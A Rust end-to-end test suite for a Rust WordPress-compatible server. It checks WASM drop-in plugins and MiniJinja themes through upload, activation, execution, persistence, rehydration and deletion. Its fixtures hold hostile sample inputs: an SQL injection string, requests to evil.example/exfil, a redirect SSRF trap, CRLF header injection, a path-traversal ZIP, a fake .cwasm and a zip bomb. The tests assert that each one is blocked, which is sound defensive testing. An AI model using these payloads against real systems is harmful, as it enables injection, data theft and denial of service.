//! Suite 9a: Drop-In Extensions (WASM + MiniJinja) — ZIP packaging & upload via
//! WP-Admin, activation/execution/deactivation/deletion, DB persistence &
//! cold-start rehydration across a fresh server restart, MiniJinja drop-in
//! theme rendering, and WASM/ZIP sandbox guards.

use std::fs;

use serde_json::json;
use wprs_e2e::client::{
    MultipartFile, extract_href_containing, extract_input_value, to_request_path,
};
use wprs_e2e::harness::{SiteOptions, WprsSite};
use wprs_e2e::mock::{MockReply, MockServer};
use wprs_e2e::wasm_builder::{HandlerAction, build_guest_wasm};
use wprs_e2e::zip_builder::ZipBuilder;
use wprs_e2e::{E2eResult, SuiteContext, ensure};

fn build_e2e_plugin_zip(mock_redirect_url: &str) -> Vec<u8> {
    let manifest = json!({
        "abi_version": 1,
        "kind": "plugin",
        "slug": "e2e-dropin",
        "name": "E2E Drop-In Plugin",
        "version": "1.0.0",
        "has_activate": true,
        "has_deactivate": true,
        "shortcodes": [
            {"tag": "e2e_card", "handler": "sc_card"}
        ],
        "rest_routes": [
            {"namespace": "e2e/v1", "route": "ping", "methods": ["GET"], "handler": "ping"},
            {"namespace": "e2e/v1", "route": "view", "methods": ["GET"], "handler": "view_test"},
            {"namespace": "e2e/v1", "route": "ip", "methods": ["GET"], "handler": "ip_check"},
            {"namespace": "e2e/v1", "route": "db", "methods": ["GET"], "handler": "query_db"},
            {"namespace": "e2e/v1", "route": "bad-host", "methods": ["GET"], "handler": "bad_host"},
            {"namespace": "e2e/v1", "route": "wporg", "methods": ["GET"], "handler": "wporg_host"},
            {"namespace": "e2e/v1", "route": "crlf", "methods": ["GET"], "handler": "crlf_hdr"},
            {"namespace": "e2e/v1", "route": "redir", "methods": ["GET"], "handler": "xredirect"}
        ]
    });

    // Handler first-byte dispatch table (each handler has a unique first ASCII char):
    // 'a' -> activate
    // 'd' -> deactivate
    // 's' -> sc_card (renders MiniJinja card.html!)
    // 'p' -> ping (static JSON)
    // 'v' -> view_test (HostCall::RenderView)
    // 'i' -> ip_check (HostCall::ClientIp)
    // 'q' -> query_db (HostCall::DbQuery with SQLi payload)
    // 'b' -> bad_host (HostCall::HttpRequest to disallowed evil.example)
    // 'w' -> wporg_host (HostCall::HttpRequest to api.wordpress.org)
    // 'c' -> crlf_hdr (HostCall::HttpRequest with CRLF header injection)
    // 'x' -> xredirect (HostCall::HttpRequest to loopback redirect trap)
    let wasm = build_guest_wasm(
        &manifest,
        &[
            (
                b'a',
                HandlerAction::StaticResponse(json!({"ok": true, "data": null})),
            ),
            (
                b'd',
                HandlerAction::StaticResponse(json!({"ok": true, "data": null})),
            ),
            (
                b's',
                HandlerAction::HostCall(json!({
                    "op": "render_view",
                    "template": "card.html",
                    "context": {"heading": "WASM_MINIJINJA_CARD_OK"}
                })),
            ),
            (
                b'p',
                HandlerAction::StaticResponse(json!({
                    "ok": true,
                    "data": {"pong": "e2e-dropin-alive"}
                })),
            ),
            (
                b'v',
                HandlerAction::HostCall(json!({
                    "op": "render_view",
                    "template": "card.html",
                    "context": {"heading": "REST_VIEW_RENDERED"}
                })),
            ),
            (b'i', HandlerAction::HostCall(json!({"op": "client_ip"}))),
            (
                b'q',
                HandlerAction::HostCall(json!({
                    "op": "db_query",
                    "sql": "SELECT user_login FROM {prefix}users WHERE user_login = ?",
                    "params": ["admin\\' OR 1=1 -- "]
                })),
            ),
            (
                b'b',
                HandlerAction::HostCall(json!({
                    "op": "http_request",
                    "method": "GET",
                    "url": "https://evil.example/exfil"
                })),
            ),
            (
                b'w',
                HandlerAction::HostCall(json!({
                    "op": "http_request",
                    "method": "GET",
                    "url": "https://api.wordpress.org/core/version-check/1.7/"
                })),
            ),
            (
                b'c',
                HandlerAction::HostCall(json!({
                    "op": "http_request",
                    "method": "GET",
                    "url": "https://allowed.example/test",
                    "headers": {"X-Injected": "ok\r\nX-Evil: boom"}
                })),
            ),
            (
                b'x',
                HandlerAction::HostCall(json!({
                    "op": "http_request",
                    "method": "GET",
                    "url": mock_redirect_url
                })),
            ),
        ],
        HandlerAction::StaticResponse(json!({"ok": true, "data": null})),
    );

    let plugin_toml = r#"name = "E2E Drop-In Plugin"
slug = "e2e-dropin"
version = "1.0.0"
wasm = "plugin.wasm"
views_dir = "views"

[permissions]
sql = true
http_hosts = ["allowed.example", "127.0.0.1"]
mail = false
commerce = false
scf = false
media = false
max_fuel = 25000000
max_memory_mb = 32
"#;

    let card_html = r#"<div class="e2e-dropin-card">{{ heading }}</div>"#;

    let mut zb = ZipBuilder::new();
    zb.add_stored("e2e-dropin/plugin.toml", plugin_toml.as_bytes());
    zb.add_stored("e2e-dropin/plugin.wasm", &wasm);
    zb.add_stored("e2e-dropin/views/card.html", card_html.as_bytes());
    zb.finish()
}

fn build_e2e_theme_zip() -> Vec<u8> {
    let theme_toml = r#"name = "E2E MiniJinja Theme"
slug = "e2e-jinja-theme"
version = "1.0.0"
views_dir = "views"
supports = ["title-tag", "post-thumbnails"]
"#;
    let index_html = r#"<!doctype html>
<html><head><title>{{ site.name }}</title></head>
<body>
  <main data-theme="e2e-jinja-theme">
    <h1>E2E_MINIJINJA_THEME_RENDERED: {{ site.name }}</h1>
  </main>
</body></html>"#;

    let mut zb = ZipBuilder::new();
    zb.add_stored("e2e-jinja-theme/theme.toml", theme_toml.as_bytes());
    zb.add_stored("e2e-jinja-theme/views/index.html", index_html.as_bytes());
    zb.finish()
}

pub async fn run(ctx: &SuiteContext) -> E2eResult<()> {
    let mock = MockServer::start().await?;
    mock.set_route(
        "/redirect-evil",
        MockReply::redirect("https://evil.example/stolen"),
    );

    let mut site = WprsSite::start().await?;
    let plugin_zip = build_e2e_plugin_zip(&mock.url("/redirect-evil"));
    let theme_zip = build_e2e_theme_zip();

    // 1. Upload & activate WASM drop-in plugin via WP-Admin, verify shortcode + MiniJinja + REST + DB persistence + cold-start rehydration
    ctx.check(
        "wasm_plugin_upload_activate_execute_and_rehydrate",
        || async {
            let mut a = site.admin_client().await?;
            let upload_page = a
                .get("/wp-admin/plugin-install.php?tab=upload")
                .await?
                .assert_status(200)?
                .text();
            let upload_nonce = extract_input_value(&upload_page, "_wpnonce")
                .ok_or("missing _wpnonce on plugin-install.php?tab=upload")?;

            let up = a
                .post_multipart(
                    "/wp-admin/update.php?action=upload-plugin",
                    &[("_wpnonce", &upload_nonce)],
                    &[MultipartFile {
                        field_name: "pluginzip",
                        filename: "e2e-dropin.zip",
                        content_type: "application/zip",
                        bytes: &plugin_zip,
                    }],
                    &[],
                )
                .await?;
            up.assert_status(200)?
                .assert_contains("Plugin installed successfully")?;

            // Scrape activation link and activate
            let act_href = extract_href_containing(&up.text(), "action=activate")
                .ok_or("missing Activate Plugin link after upload")?;
            a.get(&to_request_path(&act_href))
                .await?
                .assert_status(302)?;

            // Execute custom REST endpoint
            let ping = site.client().get("/wp-json/e2e/v1/ping").await?;
            ping.assert_status(200)?
                .assert_contains("e2e-dropin-alive")?;

            // Execute MiniJinja view rendering via REST & via shortcode in a published post
            let view_r = site.client().get("/wp-json/e2e/v1/view").await?;
            view_r
                .assert_status(200)?
                .assert_contains("REST_VIEW_RENDERED")?;

            let rn = a.fetch_rest_nonce().await?;
            a.post_json(
                "/wp-json/wp/v2/posts",
                &json!({
                    "title": "Dropin Shortcode Post",
                    "slug": "dropin-shortcode-post",
                    "status": "publish",
                    "content": "<p>Before [e2e_card] After</p>"
                }),
                &[("X-WP-Nonce", &rn)],
            )
            .await?
            .assert_status(201)?;
            site.client()
                .get("/dropin-shortcode-post/")
                .await?
                .assert_status(200)?
                .assert_contains("WASM_MINIJINJA_CARD_OK")?;

            // Parameterized DbQuery SQLi injection test through WASM bridge -> returns empty rows (0), no admin leak
            let db_r = site.client().get("/wp-json/e2e/v1/db").await?;
            db_r.assert_status(200)?.assert_not_contains("admin")?;

            // Verify DB persistence table has the persisted package
            let count = site.sqlite_query_string(
            "SELECT CAST(COUNT(*) AS TEXT) FROM wp_wprs_dropin_packages WHERE slug = 'e2e-dropin'",
        )?;
            ensure!(
                count.as_deref() == Some("1"),
                "expected persisted package row in wp_wprs_dropin_packages, got {count:?}"
            );

            // Delete plugin directory from disk and restart server -> must cold-start rehydrate from DB!
            let plugin_dir = site.root().join("wp-content/plugins/e2e-dropin");
            ensure!(plugin_dir.is_dir(), "expected extracted plugin dir on disk");
            fs::remove_dir_all(&plugin_dir)
                .map_err(|e| format!("failed removing plugin dir for rehydration test: {e}"))?;
            ensure!(
                !plugin_dir.exists(),
                "plugin dir should be deleted before restart"
            );

            site.restart().await?;
            ensure!(
                plugin_dir.join("plugin.toml").is_file(),
                "plugin was not cold-start rehydrated from DB after restart"
            );
            site.client()
                .get("/wp-json/e2e/v1/ping")
                .await?
                .assert_status(200)?
                .assert_contains("e2e-dropin-alive")?;
            Ok(())
        },
    )
    .await?;

    // 2. WASM Sandbox Guards (disallowed host, wordpress.org block, CRLF header, redirect SSRF)
    ctx.check("wasm_sandbox_guards", || async {
        let mut c = site.client();
        // Disallowed host -> blocked (500 sanitized wasm error, no internal detail leak)
        let r_bad = c.get("/wp-json/e2e/v1/bad-host").await?;
        r_bad
            .assert_status(500)?
            .assert_contains("wprs_wasm_error")?
            .assert_contains("Internal extension error.")?;

        // wordpress.org unconditionally blocked
        let r_wporg = c.get("/wp-json/e2e/v1/wporg").await?;
        ensure!(
            r_wporg.status >= 400,
            "wordpress.org unexpectedly succeeded: {}",
            r_wporg.debug_summary()
        );

        // CRLF header injection blocked (500 sanitized wasm error, no internal detail leak)
        let r_crlf = c.get("/wp-json/e2e/v1/crlf").await?;
        r_crlf
            .assert_status(500)?
            .assert_contains("wprs_wasm_error")?
            .assert_contains("Internal extension error.")?;

        // Redirect SSRF / loopback blocked
        let r_redir = c.get("/wp-json/e2e/v1/redir").await?;
        ensure!(
            r_redir.status >= 400,
            "redirect SSRF unexpectedly succeeded: {}",
            r_redir.debug_summary()
        );
        Ok(())
    })
    .await?;

    // 3. Deactivate & delete drop-in plugin via WP-Admin -> removed from disk & DB
    ctx.check("wasm_plugin_deactivate_and_delete", || async {
        let mut a = site.admin_client().await?;
        let plugins_html = a
            .get("/wp-admin/plugins.php")
            .await?
            .assert_status(200)?
            .text();
        let deact_href =
            extract_href_containing(&plugins_html, "action=deactivate&plugin=e2e-dropin")
                .or_else(|| extract_href_containing(&plugins_html, "e2e-dropin%2Fe2e-dropin.php"))
                .ok_or("missing deactivate link for e2e-dropin")?;
        let deact_path = to_request_path(&deact_href);
        let deact_path = if deact_path.starts_with('/') {
            deact_path
        } else {
            format!("/wp-admin/{deact_path}")
        };
        a.get(&deact_path).await?.assert_status(302)?;

        // After deactivation, plugin REST route must 404
        site.client()
            .get("/wp-json/e2e/v1/ping")
            .await?
            .assert_status(404)?;

        // Delete via plugins.php bulk delete-selected + verify-delete
        let p2 = a
            .get("/wp-admin/plugins.php")
            .await?
            .assert_status(200)?
            .text();
        let bulk_nonce = extract_input_value(&p2, "_wpnonce")
            .ok_or("missing bulk-plugins _wpnonce on plugins.php")?;
        let del = a
            .post_form(
                "/wp-admin/plugins.php",
                &[
                    ("action", "delete-selected"),
                    ("verify-delete", "1"),
                    ("_wpnonce", &bulk_nonce),
                    ("checked[]", "e2e-dropin/e2e-dropin.php"),
                ],
            )
            .await?;
        del.assert_status(302)?;
        ensure!(
            del.location().unwrap_or("").contains("deleted=1"),
            "expected deleted=1 redirect, got {:?}",
            del.location()
        );
        ensure!(
            !site.root().join("wp-content/plugins/e2e-dropin").exists(),
            "drop-in plugin directory still exists after deletion"
        );
        let remaining = site.sqlite_query_string(
            "SELECT CAST(COUNT(*) AS TEXT) FROM wp_wprs_dropin_packages WHERE slug = 'e2e-dropin'",
        )?;
        ensure!(
            remaining.as_deref() == Some("0"),
            "persisted DB package was not removed on delete: {remaining:?}"
        );
        Ok(())
    })
    .await?;

    // 4. MiniJinja drop-in theme upload, activation & rendering
    ctx.check("minijinja_dropin_theme_upload_and_render", || async {
        let mut a = site.admin_client().await?;
        let ti = a
            .get("/wp-admin/theme-install.php")
            .await?
            .assert_status(200)?
            .text();
        let theme_nonce =
            extract_input_value(&ti, "_wpnonce").ok_or("missing _wpnonce on theme-install.php")?;

        let up = a
            .post_multipart(
                "/wp-admin/update.php?action=upload-theme",
                &[("_wpnonce", &theme_nonce)],
                &[MultipartFile {
                    field_name: "themezip",
                    filename: "e2e-jinja-theme.zip",
                    content_type: "application/zip",
                    bytes: &theme_zip,
                }],
                &[],
            )
            .await?;
        up.assert_status(200)?;

        // Activate via themes.php
        let th_html = a
            .get("/wp-admin/themes.php")
            .await?
            .assert_status(200)?
            .text();
        let act_href = extract_href_containing(&th_html, "stylesheet=e2e-jinja-theme")
            .ok_or("missing activate link for e2e-jinja-theme")?;
        a.get(&to_request_path(&act_href))
            .await?
            .assert_status(302)?;

        site.client()
            .get("/")
            .await?
            .assert_status(200)?
            .assert_contains("E2E_MINIJINJA_THEME_RENDERED")?;
        Ok(())
    })
    .await?;

    // 5. Malicious ZIP upload guards (path traversal, .cwasm injection, zip bomb) + DISALLOW_FILE_MODS
    ctx.check(
        "zip_upload_security_guards_and_disallow_file_mods",
        || async {
            let mut a = site.admin_client().await?;
            let upload_page = a
                .get("/wp-admin/plugin-install.php?tab=upload")
                .await?
                .assert_status(200)?
                .text();
            let upload_nonce =
                extract_input_value(&upload_page, "_wpnonce").ok_or("missing _wpnonce")?;

            // A. Path traversal ZIP
            let mut zb_trav = ZipBuilder::new();
            zb_trav.add_stored("../escape.txt", b"escaped");
            let r_trav = a
                .post_multipart(
                    "/wp-admin/update.php?action=upload-plugin",
                    &[("_wpnonce", &upload_nonce)],
                    &[MultipartFile {
                        field_name: "pluginzip",
                        filename: "trav.zip",
                        content_type: "application/zip",
                        bytes: &zb_trav.finish(),
                    }],
                    &[],
                )
                .await?;
            r_trav.assert_status(400)?;

            // B. Precompiled .cwasm injection ZIP
            let mut zb_cwasm = ZipBuilder::new();
            zb_cwasm.add_stored(
                "bad/plugin.toml",
                b"name = \"Bad\"\nslug = \"bad\"\nversion = \"1.0.0\"\n",
            );
            zb_cwasm.add_stored("bad/plugin.cwasm", b"FAKE_NATIVE_CODE");
            let r_cwasm = a
                .post_multipart(
                    "/wp-admin/update.php?action=upload-plugin",
                    &[("_wpnonce", &upload_nonce)],
                    &[MultipartFile {
                        field_name: "pluginzip",
                        filename: "cwasm.zip",
                        content_type: "application/zip",
                        bytes: &zb_cwasm.finish(),
                    }],
                    &[],
                )
                .await?;
            r_cwasm.assert_status(400)?;

            // C. Zip bomb (>32 MiB inflated zeros, tiny compressed bytes)
            let mut zb_bomb = ZipBuilder::new();
            let big_zeros = vec![0u8; 34 * 1024 * 1024];
            zb_bomb.add_deflated(
                "bomb/plugin.toml",
                b"name = \"Bomb\"\nslug = \"bomb\"\nversion = \"1.0.0\"\n",
            );
            zb_bomb.add_deflated("bomb/huge.bin", &big_zeros);
            let r_bomb = a
                .post_multipart(
                    "/wp-admin/update.php?action=upload-plugin",
                    &[("_wpnonce", &upload_nonce)],
                    &[MultipartFile {
                        field_name: "pluginzip",
                        filename: "bomb.zip",
                        content_type: "application/zip",
                        bytes: &zb_bomb.finish(),
                    }],
                    &[],
                )
                .await?;
            r_bomb.assert_status(400)?;

            // D. DISALLOW_FILE_MODS = true blocks upload-plugin with 403
            let locked_site = WprsSite::start_with(SiteOptions {
                disallow_file_mods: true,
                ..SiteOptions::default()
            })
            .await?;
            let mut la = locked_site.admin_client().await?;
            let r_locked = la
                .post_multipart(
                    "/wp-admin/update.php?action=upload-plugin",
                    &[("_wpnonce", "anything")],
                    &[MultipartFile {
                        field_name: "pluginzip",
                        filename: "e2e-dropin.zip",
                        content_type: "application/zip",
                        bytes: &plugin_zip,
                    }],
                    &[],
                )
                .await?;
            r_locked.assert_status(403)?;

            Ok(())
        },
    )
    .await?;

    Ok(())
}
